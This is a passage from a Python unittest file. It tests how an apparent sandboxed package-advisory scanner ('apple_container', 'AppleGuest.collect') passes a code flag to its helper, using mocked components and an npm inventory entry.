        run = Run("sandbox", time.monotonic() + 60, {"read_bytes": 1_000_000}, lambda: False)
        ahead = apple_container._Ahead(Tools(), entries, run, False)
        try:
            done.wait(0.2)
            self.assertEqual(called, [])
        finally:
            ahead.close()

    def test_guest_collect_forwards_code_to_ahead(self):
        import advisories
        import apple_container
        from guest.packages import Entry, Inventory
        guest = apple_container.AppleGuest.__new__(apple_container.AppleGuest)
        guest._tools = object()
        seen = []

        class Ahead:
            def __init__(self, tools, entries, run, code=True):
                seen.append(code)

            def close(self):
                pass

        inventory = Inventory((Entry("npm", "a", "1.0.0", True, "registry", "package-lock.json", ()),), ())
        run = Run("sandbox", time.monotonic() + 60, {"read_bytes": 1_000_000}, lambda: False)
        batch = advisories.Batch((), (), (), True)
        with mock.patch.object(apple_container, "_Ahead", Ahead), \
             mock.patch.object(advisories, "collect", return_value=batch) as collect:
            result = apple_container.AppleGuest.collect(guest, inventory, run, False)
        self.assertIs(result, batch)
        self.assertEqual(seen, [False])
        self.assertEqual(collect.call_args[0][3], False)


if __name__ == "__main__":
    unittest.main()
